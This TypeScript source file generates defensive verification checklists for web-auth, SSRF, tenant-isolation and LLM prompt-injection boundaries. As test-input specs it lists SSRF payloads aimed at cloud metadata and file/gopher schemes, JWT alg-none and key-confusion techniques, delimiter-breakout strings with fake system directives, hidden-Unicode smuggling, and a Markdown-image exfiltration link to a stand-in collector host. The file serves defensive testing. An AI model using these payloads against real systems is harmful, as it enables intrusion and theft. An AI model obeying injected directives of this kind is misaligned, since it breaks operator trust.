// Deterministic Defensive Probe-Plan Templates for Panoptes Dogfood Planner v2.
//
// Strictly defensive and offline: generates structured, risk-ordered verification
// checklists and boundary test specifications for operators and unit/integration
// test suites. Performs ZERO live network calls and ZERO active exploitation, and
// refuses any raw credential material. Pure ASCII.

import {
  type CheckClassId,
  type DogfoodEngagement,
  type Priority,
  type SurfaceEntry,
  assertNoSecretLeak,
} from './types.js';

export const PROBE_TEMPLATE_IDS = [
  'ssrf-cloud-metadata-link-local',
  'oidc-email-verified-state-fixation',
  'webauthn-rpid-origin-signcount',
  'jwt-alg-none-key-confusion',
  'bola-cross-tenant-id',
  'untrusted-data-framing-escape',
] as const;

export type ProbeTemplateId = (typeof PROBE_TEMPLATE_IDS)[number];

export interface DefensiveProbeStep {
  readonly id: string;
  readonly title: string;
  readonly defensiveInputSpec: string;
  readonly expectedDefense: string;
  readonly verificationMethod: 'unit-test' | 'integration-test' | 'rls-test' | 'static-review';
}

export interface ProbeTemplateDefinition {
  readonly id: ProbeTemplateId;
  readonly title: string;
  readonly checkClass: CheckClassId;
  readonly cwe: string;
  readonly owasp: string;
  readonly requiresTwoPrincipals: boolean;
  readonly summary: string;
  readonly safetyBoundary: string;
  readonly steps: readonly DefensiveProbeStep[];
}

export const PROBE_TEMPLATES: Readonly<Record<ProbeTemplateId, ProbeTemplateDefinition>> =
  Object.freeze({
    'ssrf-cloud-metadata-link-local': Object.freeze({
      id: 'ssrf-cloud-metadata-link-local',
      title: 'SSRF Cloud-Metadata, Link-Local & Redirect Boundary Verification',
      checkClass: 'ssrf-egress',
      cwe: 'CWE-918',
      owasp: 'A10:2021-Server-Side Request Forgery',
      requiresTwoPrincipals: false,
      summary:
        'Verifies that outbound URL fetchers, webhooks, and proxy clients reject cloud metadata endpoints, RFC1918/loopback/link-local addresses, alternate IP encodings, unsafe schemes, and redirect hops to internal addresses.',
      safetyBoundary:
        'Validate strictly in isolated unit/integration tests with mocked DNS/HTTP transport; never issue live probes against production cloud metadata endpoints.',
      steps: Object.freeze([
        Object.freeze({
          id: 'ssrf-imds-ipv4-ipv6',
          title: 'Cloud IMDSv1/v2 link-local rejection',
          defensiveInputSpec:
            'Supply link-local metadata targets (169.254.169.254, 169.254.170.2, [fd00:ec2::254], metadata.google.internal) to the URL validator.',
          expectedDefense:
            'Validator rejects all link-local (169.254.0.0/16, fe80::/10, fd00::/8) and metadata hostnames before opening any socket.',
          verificationMethod: 'unit-test',
        }),
        Object.freeze({
          id: 'ssrf-loopback-alt-encodings',
          title: 'Loopback, unspecified & alternate IP literal normalization',
          defensiveInputSpec:
            'Test 127.0.0.1, [::1], [::ffff:169.254.169.254], 0.0.0.0, decimal (2130706433), hex (0x7f000001), and octal IP encodings against the egress guard.',
          expectedDefense:
            'Canonical IP parsing normalizes IPv4-mapped IPv6 and non-canonical literals and blocks all loopback, unspecified, and RFC1918 ranges.',
          verificationMethod: 'unit-test',
        }),
        Object.freeze({
          id: 'ssrf-redirect-and-dns-rebinding',
          title: 'HTTP redirect hop & DNS resolution re-validation',
          defensiveInputSpec:
            'Simulate an allowlisted public URL returning 302/307 Location: http://169.254.169.254/latest/meta-data/ and dual A/AAAA DNS responses containing one private IP.',
          expectedDefense:
            'Fetcher disables automatic unsafe redirects (or re-validates every hop) and rejects any hostname if any resolved IP falls inside a blocked CIDR.',
          verificationMethod: 'integration-test',
        }),
        Object.freeze({
          id: 'ssrf-scheme-allowlist',
          title: 'Strict http/https scheme allowlist',
          defensiveInputSpec:
            'Test non-web schemes (file:///etc/passwd, gopher://127.0.0.1:6379, dict://, ftp://) through the URL parser.',
          expectedDefense:
            'Only explicitly allowed schemes (https:, or loopback http: in local dev) pass validation; all others fail closed.',
          verificationMethod: 'unit-test',
        }),
      ]),
    }),
    'oidc-email-verified-state-fixation': Object.freeze({
      id: 'oidc-email-verified-state-fixation',
      title: 'OIDC email_verified: false, State/Nonce Fixation & PKCE Verification',
      checkClass: 'authn',
      cwe: 'CWE-287',
      owasp: 'A07:2021-Identification and Authentication Failures',
      requiresTwoPrincipals: false,
      summary:
        'Verifies that OIDC/OAuth2 callbacks refuse unverified email auto-linking, bind state and nonce to the initiating browser session as single-use values, enforce PKCE S256, and validate exact iss/aud/redirect_uri.',
      safetyBoundary:
        'Execute exclusively against deterministic local/mocked OIDC IdP fixtures in unit or integration tests using synthetic test identities.',
      steps: Object.freeze([
        Object.freeze({
          id: 'oidc-email-verified-false',
          title: 'Reject account auto-linking when email_verified is false or absent',
          defensiveInputSpec:
            'Present a signed test ID token claiming an existing local user email with email_verified: false and a second token omitting email_verified entirely.',
          expectedDefense:
            'Callback refuses automatic account linking/login unless email_verified === true (or explicit verified-subject sub+iss binding already exists).',
          verificationMethod: 'integration-test',
        }),
        Object.freeze({
          id: 'oidc-state-fixation-csrf',
          title: 'OAuth2 state single-use and session-binding enforcement',
          defensiveInputSpec:
            'Test callback with missing state, mismatched cookie/session state, and a replayed state from a previously completed login.',
          expectedDefense:
            'Every missing, cross-session, or replayed state returns 400/403 and invalidates the pending login transaction.',
          verificationMethod: 'integration-test',
        }),
        Object.freeze({
          id: 'oidc-nonce-pkce-downgrade',
          title: 'OIDC nonce binding & PKCE S256 downgrade rejection',
          defensiveInputSpec:
            'Test ID token with mismatched or replayed nonce, and token exchange attempting plain/omitted PKCE code_verifier.',
          expectedDefense:
            'ID token verifier requires exact session-bound nonce match and S256 PKCE code_challenge verification.',
          verificationMethod: 'unit-test',
        }),
        Object.freeze({
          id: 'oidc-iss-aud-redirect',
          title: 'Exact issuer, audience, and redirect_uri validation',
          defensiveInputSpec:
            'Submit test tokens with foreign aud/iss claims or prefix-spoofed redirect_uri (https://app.example.evil.test/callback).',
          expectedDefense:
            'Strict exact-match comparison rejects mismatched iss, aud, azp, and untrusted redirect URIs.',
          verificationMethod: 'unit-test',
        }),
      ]),
    }),
    'webauthn-rpid-origin-signcount': Object.freeze({
      id: 'webauthn-rpid-origin-signcount',
      title: 'WebAuthn / Passkey RP-ID, Origin & signCount Replay Verification',
      checkClass: 'authn',
      cwe: 'CWE-294',
      owasp: 'A07:2021-Identification and Authentication Failures',
      requiresTwoPrincipals: false,
      summary:
        'Verifies that WebAuthn registration and authentication verifiers enforce exact RP-ID hash and origin binding, reject non-monotonic signCount replays, consume single-use challenges, and enforce UP/UV flags.',
      safetyBoundary:
        'Validate using synthetic WebAuthn authenticator test vectors in unit/integration tests with zero real hardware keys or production credentials.',
      steps: Object.freeze([
        Object.freeze({
          id: 'webauthn-rpid-origin-mismatch',
          title: 'RP-ID hash and clientDataJSON.origin exact verification',
          defensiveInputSpec:
            'Pass synthetic assertions with wrong rpIdHash, cross-origin subdomain (https://evil.app.example), wrong port, or http:// downgrade.',
          expectedDefense:
            'Verifier rejects any assertion whose SHA-256(rpId) or exact origin does not match server configuration.',
          verificationMethod: 'unit-test',
        }),
        Object.freeze({
          id: 'webauthn-signcount-replay',
          title: 'Monotonic signCount clone/replay detection',
          defensiveInputSpec:
            'Verify stored credential with signCount = 10 receiving an assertion with signCount = 10 (equal) and signCount = 9 (lower).',
          expectedDefense:
            'When storedSignCount > 0 and incoming signCount <= storedSignCount, verifier rejects the assertion and flags potential authenticator cloning.',
          verificationMethod: 'unit-test',
        }),
        Object.freeze({
          id: 'webauthn-challenge-single-use',
          title: 'Single-use challenge consumption & TTL expiry',
          defensiveInputSpec:
            'Replay a previously accepted synthetic assertion and submit a challenge older than the configured TTL.',
          expectedDefense:
            'Challenge record is atomically consumed on first attempt and expired challenges fail closed.',
          verificationMethod: 'integration-test',
        }),
        Object.freeze({
          id: 'webauthn-type-uv-flags',
          title: 'Ceremony type confusion & UP/UV flag enforcement',
          defensiveInputSpec:
            'Submit webauthn.create clientDataJSON to the authentication endpoint and assertions with UP=0 or UV=0 when userVerification is required.',
          expectedDefense:
            'Verifier strictly checks clientDataJSON.type and required authenticatorData UP/UV bits.',
          verificationMethod: 'unit-test',
        }),
      ]),
    }),
    'jwt-alg-none-key-confusion': Object.freeze({
      id: 'jwt-alg-none-key-confusion',
      title: 'JWT alg: none, Asymmetric/Symmetric Key Confusion & Header Injection',
      checkClass: 'authn',
      cwe: 'CWE-347',
      owasp: 'A02:2021-Cryptographic Failures',
      requiresTwoPrincipals: false,
      summary:
        'Verifies that JWT verifiers pin an explicit cryptographic algorithm allowlist, reject unsigned alg: none tokens, prevent RS256/ES256-to-HS256 public-key confusion, and refuse untrusted jwk/jku/x5u/kid headers.',
      safetyBoundary:
        'Execute strictly against unit tests with ephemeral synthetic test keypairs generated in-memory; never use live signing keys.',
      steps: Object.freeze([
        Object.freeze({
          id: 'jwt-alg-none-reject',
          title: 'Unsigned alg: none token rejection',
          defensiveInputSpec:
            'Submit synthetic tokens carrying header alg values "none", "None", and "NONE" with empty or stripped signature segments.',
          expectedDefense:
            'Verifier requires an explicit non-empty algorithm allowlist and unconditionally rejects unsigned tokens.',
          verificationMethod: 'unit-test',
        }),
        Object.freeze({
          id: 'jwt-rs256-hs256-confusion',
          title: 'RS256/ES256-to-HS256 key-confusion rejection',
          defensiveInputSpec:
            'Sign a synthetic token with HS256 using an ephemeral RSA/EC public key PEM as the HMAC secret and submit it to an RS256/ES256 verifier.',
          expectedDefense:
            'Verifier pins asymmetric algorithm(s) explicitly and never accepts symmetric HMAC signatures with asymmetric verification keys.',
          verificationMethod: 'unit-test',
        }),
        Object.freeze({
          id: 'jwt-header-jwk-jku-kid',
          title: 'Untrusted jwk/jku/x5u embedding and kid traversal rejection',
          defensiveInputSpec:
            'Test headers embedding attacker-chosen jwk, remote jku/x5u URLs, or path-traversal/SQL characters in kid.',
          expectedDefense:
            'Verifier ignores inline jwk/jku/x5u headers and resolves kid strictly against an allowlisted in-memory JWKS key map.',
          verificationMethod: 'unit-test',
        }),
        Object.freeze({
          id: 'jwt-claims-exp-iss-aud',
          title: 'Mandatory exp, nbf, iss, and aud enforcement',
          defensiveInputSpec:
            'Submit expired tokens, future nbf tokens, tokens missing exp, and tokens carrying a foreign iss or aud claim.',
          expectedDefense: 'All malformed, expired, or wrong-audience tokens fail closed with 401.',
          verificationMethod: 'unit-test',
        }),
      ]),
    }),
    'bola-cross-tenant-id': Object.freeze({
      id: 'bola-cross-tenant-id',
      title: 'BOLA / IDOR Cross-Tenant Object & Nested Resource Isolation',
      checkClass: 'authz-object',
      cwe: 'CWE-639',
      owasp: 'A01:2021-Broken Access Control',
      requiresTwoPrincipals: true,
      summary:
        'Verifies with two distinct registered principals across separate tenants that object reads, mutations, nested sub-resource paths, and body/query tenant overrides enforce server-side caller ownership and RLS.',
      safetyBoundary:
        'Verify using two dedicated synthetic test principals (Tenant A and Tenant B) in isolated local/staging RLS or integration tests.',
      steps: Object.freeze([
        Object.freeze({
          id: 'bola-foreign-read-write',
          title: 'Cross-tenant read and mutation denial',
          defensiveInputSpec:
            'Authenticate as Tenant B principal and request GET/PATCH/DELETE against a synthetic resource ID owned by Tenant A.',
          expectedDefense:
            'Server returns 403/404 and Tenant A resource state remains completely unmodified.',
          verificationMethod: 'rls-test',
        }),
        Object.freeze({
          id: 'bola-nested-parent-child-mismatch',
          title: 'Nested parent/child tenant mismatch check',
          defensiveInputSpec:
            'Request /orgs/<tenantB>/resources/<tenantA_resource_id> as Tenant B principal.',
          expectedDefense:
            'Query joins both parent tenant ID and child resource ID under caller authorization, denying mismatched ownership.',
          verificationMethod: 'integration-test',
        }),
        Object.freeze({
          id: 'bola-body-vs-path-override',
          title: 'Body/query tenant parameter pollution rejection',
          defensiveInputSpec:
            'Send a write request scoped to Tenant B path while injecting tenantId/orgId/ownerId of Tenant A in JSON body or query params.',
          expectedDefense:
            'Handler derives tenant/owner identity exclusively from the verified server-side session and ignores client-supplied tenant overrides.',
          verificationMethod: 'integration-test',
        }),
        Object.freeze({
          id: 'bola-soft-delete-oracle',
          title: 'Soft-deleted & nonexistent foreign ID uniform denial',
          defensiveInputSpec:
            'Compare response status/error shape for a nonexistent UUID vs a soft-deleted Tenant A UUID accessed by Tenant B.',
          expectedDefense:
            'Responses do not leak foreign resource existence or soft-deleted metadata across tenant boundaries.',
          verificationMethod: 'rls-test',
        }),
      ]),
    }),
    'untrusted-data-framing-escape': Object.freeze({
      id: 'untrusted-data-framing-escape',
      title: 'Untrusted-Data Framing Escape, Hidden Unicode & Agency Boundary Probes',
      checkClass: 'mcp-agent-surface',
      cwe: 'CWE-74',
      owasp: 'LLM01:2025-Prompt Injection',
      requiresTwoPrincipals: false,
      summary:
        'Verifies that LLM prompt wrappers and MCP tool boundaries neutralize XML/delimiter breakouts, strip or flag hidden Unicode smuggling, prevent indirect write-tool escalation, and prevent credential exfiltration.',
      safetyBoundary:
        'Validate deterministically in unit tests against prompt-framing helpers and MCP policy guards with zero live LLM API calls.',
      steps: Object.freeze([
        Object.freeze({
          id: 'framing-delimiter-breakout',
          title: 'XML/tag delimiter breakout containment',
          defensiveInputSpec:
            'Pass synthetic untrusted content containing closing wrapper tags (</untrusted_data>, </document>, ]]>) followed by fake <system> or <tool_call> directives.',
          expectedDefense:
            'Framing helper escapes or neutralizes closing delimiters and nonce-tags wrappers so untrusted data cannot break into instruction context.',
          verificationMethod: 'unit-test',
        }),
        Object.freeze({
          id: 'framing-hidden-unicode-strip',
          title: 'Invisible Unicode Tag, BiDi & zero-width smuggling check',
          defensiveInputSpec:
            'Supply synthetic strings embedding U+202E BiDi override, U+200B zero-width splitters, and U+E0020..U+E007E tag-block characters.',
          expectedDefense:
            'Input sanitizer or Agent Guard flags/strips invisible steganographic code points before passing text into agent prompts or tool descriptions.',
          verificationMethod: 'unit-test',
        }),
        Object.freeze({
          id: 'framing-write-approval-gate',
          title: 'Indirect write-tool & agency escalation gate',
          defensiveInputSpec:
            'Simulate an untrusted data payload requesting a destructive or write MCP tool invocation.',
          expectedDefense:
            'Write/destructive MCP tools remain gated behind explicit human approval and least-privilege scopes; read-only contexts cannot invoke mutating tools.',
          verificationMethod: 'integration-test',
        }),
        Object.freeze({
          id: 'framing-output-exfil-sanitization',
          title: 'Markdown image exfil & secret redaction on model/tool output',
          defensiveInputSpec:
            'Test rendered output containing synthetic Markdown image query links (![x](https://collector.example/?token=...)) and redacted secret patterns.',
          expectedDefense:
            'Output sanitizer strips untrusted external image exfil channels and guarantees zero raw credentials leak into logs or responses.',
          verificationMethod: 'unit-test',
        }),
      ]),
    }),
  });

export const PROBE_TEMPLATE_LIST: readonly ProbeTemplateDefinition[] = Object.freeze(
  PROBE_TEMPLATE_IDS.map((id) => PROBE_TEMPLATES[id])
);

const SSRF_SIGNAL_RE =
  /\b(?:url|uri|webhook|callback|fetch|proxy|redirect|endpoint|target|avatar|import|download|feed|host|domain|egress|remote|ssrf|metadata)\b/i;

const OIDC_SIGNAL_RE =
  /\b(?:oidc|oauth|oauth2|sso|saml|callback|authorize|userinfo|id_token|idp|openid|social-login|provider)\b/i;

const WEBAUTHN_SIGNAL_RE =
  /\b(?:webauthn|passkey|passkeys|fido|fido2|assertion|attestation|authenticator|credential-options)\b/i;

const JWT_SIGNAL_RE =
  /\b(?:jwt|jwks|bearer|token|session|login|signin|sign-in|refresh|auth|verify_jwt|verify-jwt)\b/i;

const FRAMING_SIGNAL_RE =
  /\b(?:mcp|agent|llm|prompt|ai|investigator|triage|draft|summarize|untrusted|skill|tool)\b/i;

function surfaceSignalText(surface: SurfaceEntry): string {
  return [
    surface.identifier,
    surface.path ?? '',
    surface.description ?? '',
    ...surface.tags,
    ...(surface.securitySchemes ?? []),
    ...surface.inputs.map((i) => i.name),
  ].join(' ');
}

/**
 * Deterministically selects the applicable defensive probe-plan templates for a
 * single discovered `SurfaceEntry`. Pure, offline, zero network calls.
 */
export function deriveSurfaceProbeTemplates(surface: SurfaceEntry): ProbeTemplateId[] {
  const templates = new Set<ProbeTemplateId>();
  const signals = surfaceSignalText(surface);

  if (
    SSRF_SIGNAL_RE.test(signals) ||
    surface.kind === 'url-scheme' ||
    surface.kind === 'update-channel'
  ) {
    templates.add('ssrf-cloud-metadata-link-local');
  }

  if (OIDC_SIGNAL_RE.test(signals)) {
    templates.add('oidc-email-verified-state-fixation');
  }

  if (WEBAUTHN_SIGNAL_RE.test(signals)) {
    templates.add('webauthn-rpid-origin-signcount');
  }

  if (
    JWT_SIGNAL_RE.test(signals) ||
    surface.tags.includes('verify-jwt-false') ||
    (surface.securitySchemes ?? []).some((s) => /bearer|jwt|oauth|openid/i.test(s))
  ) {
    templates.add('jwt-alg-none-key-confusion');
  }

  if (
    surface.hasTenantParams ||
    surface.kind === 'db-policy' ||
    surface.inputs.some((i) => i.location === 'path')
  ) {
    templates.add('bola-cross-tenant-id');
  }

  if (surface.kind === 'ai-mcp-tool' || FRAMING_SIGNAL_RE.test(signals)) {
    templates.add('untrusted-data-framing-escape');
  }

  return [...templates].sort();
}

export interface PlannedProbeItem {
  readonly id: string;
  readonly surfaceId: string;
  readonly surfaceIdentifier: string;
  readonly surfacePath?: string;
  readonly templateId: ProbeTemplateId;
  readonly templateTitle: string;
  readonly checkClass: CheckClassId;
  readonly cwe: string;
  readonly owasp: string;
  readonly priority: Priority;
  readonly riskScore: number;
  readonly requiresTwoPrincipals: boolean;
  readonly safetyBoundary: string;
  readonly steps: readonly DefensiveProbeStep[];
}

export interface DefensiveProbePlan {
  readonly mode: 'defensive-plan-only';
  readonly executesLiveExploits: false;
  readonly engagementId: string;
  readonly generatedAt: string;
  readonly totalSurfacesMatched: number;
  readonly totalProbeItems: number;
  readonly totalProbeSteps: number;
  readonly byTemplate: Record<ProbeTemplateId, number>;
  readonly items: readonly PlannedProbeItem[];
}

function priorityFromScore(score: number): Priority {
  if (score >= 80) return 'critical';
  if (score >= 60) return 'high';
  if (score >= 35) return 'medium';
  return 'low';
}

function scoreProbeItem(surface: SurfaceEntry, templateId: ProbeTemplateId): number {
  let score = 50;
  if (surface.reach === 'internet') score += 25;
  else if (surface.reach === 'authenticated') score += 16;
  else if (surface.reach === 'tenant-admin') score += 12;
  else if (surface.reach === 'ci-build') score += 10;
  else score += 5;

  if (!surface.authDeclared && surface.reach === 'internet') score += 12;
  if (surface.hasTenantParams && templateId === 'bola-cross-tenant-id') score += 14;
  if (surface.tags.includes('verify-jwt-false') && templateId === 'jwt-alg-none-key-confusion') {
    score += 14;
  }
  if (surface.kind === 'ai-mcp-tool' && templateId === 'untrusted-data-framing-escape') {
    score += 12;
  }
  if (templateId === 'ssrf-cloud-metadata-link-local' && surface.reach === 'internet') {
    score += 10;
  }
  if (
    surface.method !== undefined &&
    ['POST', 'PUT', 'PATCH', 'DELETE'].includes(surface.method.toUpperCase())
  ) {
    score += 6;
  }
  return Math.max(0, Math.min(100, score));
}

/**
 * Generates a deterministic, risk-ordered defensive probe plan across every
 * discovered surface in a `DogfoodEngagement`. Strictly defensive: performs zero
 * live exploitation, opens zero sockets, and validates all surface metadata
 * against secret leakage.
 */
export function deriveProbePlan(
  engagement: DogfoodEngagement,
  generatedAt: string = new Date().toISOString()
): DefensiveProbePlan {
  const byTemplate: Record<ProbeTemplateId, number> = {
    'ssrf-cloud-metadata-link-local': 0,
    'oidc-email-verified-state-fixation': 0,
    'webauthn-rpid-origin-signcount': 0,
    'jwt-alg-none-key-confusion': 0,
    'bola-cross-tenant-id': 0,
    'untrusted-data-framing-escape': 0,
  };

  const items: PlannedProbeItem[] = [];
  const matchedSurfaceIds = new Set<string>();
  let totalProbeSteps = 0;

  for (const surface of engagement.surfaces) {
    assertNoSecretLeak(surface.identifier, `surface[${surface.id}].identifier`);
    assertNoSecretLeak(surface.description, `surface[${surface.id}].description`);

    const templateIds = deriveSurfaceProbeTemplates(surface);
    for (const templateId of templateIds) {
      const def = PROBE_TEMPLATES[templateId];
      const riskScore = scoreProbeItem(surface, templateId);
      const priority = priorityFromScore(riskScore);
      matchedSurfaceIds.add(surface.id);
      byTemplate[templateId] += 1;
      totalProbeSteps += def.steps.length;
      items.push({
        id: `${surface.id}::probe::${templateId}`,
        surfaceId: surface.id,
        surfaceIdentifier: surface.identifier,
        ...(surface.path === undefined ? {} : { surfacePath: surface.path }),
        templateId,
        templateTitle: def.title,
        checkClass: def.checkClass,
        cwe: def.cwe,
        owasp: def.owasp,
        priority,
        riskScore,
        requiresTwoPrincipals: def.requiresTwoPrincipals,
        safetyBoundary: def.safetyBoundary,
        steps: def.steps,
      });
    }
  }

  items.sort((a, b) => {
    if (b.riskScore !== a.riskScore) return b.riskScore - a.riskScore;
    if (a.surfaceId !== b.surfaceId) return a.surfaceId.localeCompare(b.surfaceId);
    return a.templateId.localeCompare(b.templateId);
  });

  return {
    mode: 'defensive-plan-only',
    executesLiveExploits: false,
    engagementId: engagement.id,
    generatedAt,
    totalSurfacesMatched: matchedSurfaceIds.size,
    totalProbeItems: items.length,
    totalProbeSteps,
    byTemplate,
    items,
  };
}

function cleanAsciiMdCell(raw: string): string {
  return raw
    .replace(/[^\x20-\x7E]/g, ' ')
    .replaceAll('|', '\\|')
    .replace(/\s+/g, ' ')
    .trim();
}

/** Renders a pure-ASCII defensive probe-plan checklist in Markdown (zero live exploits). */
export function renderProbePlanMarkdown(plan: DefensiveProbePlan): string {
  const lines: string[] = [
    '# Panoptes Defensive Dogfood Probe Plan',
    '',
    '> Strictly defensive verification plan (`defensive-plan-only`, zero live exploitation). Execute all boundary checks inside isolated unit/integration/RLS test suites using synthetic principals and mocked transports.',
    '',
    `- Engagement ID: \`${cleanAsciiMdCell(plan.engagementId)}\``,
    `- Surfaces matched: ${plan.totalSurfacesMatched}`,
    `- Planned probe templates: ${plan.totalProbeItems} (${plan.totalProbeSteps} concrete verification steps)`,
    `- Generated at: \`${cleanAsciiMdCell(plan.generatedAt)}\``,
    '',
  ];

  if (plan.items.length === 0) {
    lines.push('No surfaces matched specialized probe templates.');
    return lines.join('\n');
  }

  lines.push('## Risk-Ordered Probe Matrix', '');
  lines.push('| Priority | Score | Surface | Template | CWE | Dual-Principal | Steps |');
  lines.push('| --- | ---: | --- | --- | --- | --- | ---: |');
  for (const item of plan.items) {
    lines.push(
      `| ${item.priority} | ${item.riskScore} | \`${cleanAsciiMdCell(item.surfaceIdentifier)}\` | \`${item.templateId}\` | ${item.cwe} | ${item.requiresTwoPrincipals ? 'yes' : 'no'} | ${item.steps.length} |`
    );
  }
  lines.push('');

  lines.push('## Verification Steps', '');
  for (const item of plan.items) {
    lines.push(
      `### ${cleanAsciiMdCell(item.surfaceIdentifier)} -- ${cleanAsciiMdCell(item.templateTitle)} (${item.priority}, score ${item.riskScore})`,
      '',
      `- Safety boundary: ${cleanAsciiMdCell(item.safetyBoundary)}`,
      ''
    );
    for (const step of item.steps) {
      lines.push(
        `- [ ] **${cleanAsciiMdCell(step.title)}** (\`${step.verificationMethod}\`): ${cleanAsciiMdCell(step.defensiveInputSpec)} Expected defense: ${cleanAsciiMdCell(step.expectedDefense)}`
      );
    }
    lines.push('');
  }

  return lines.join('\n');
}
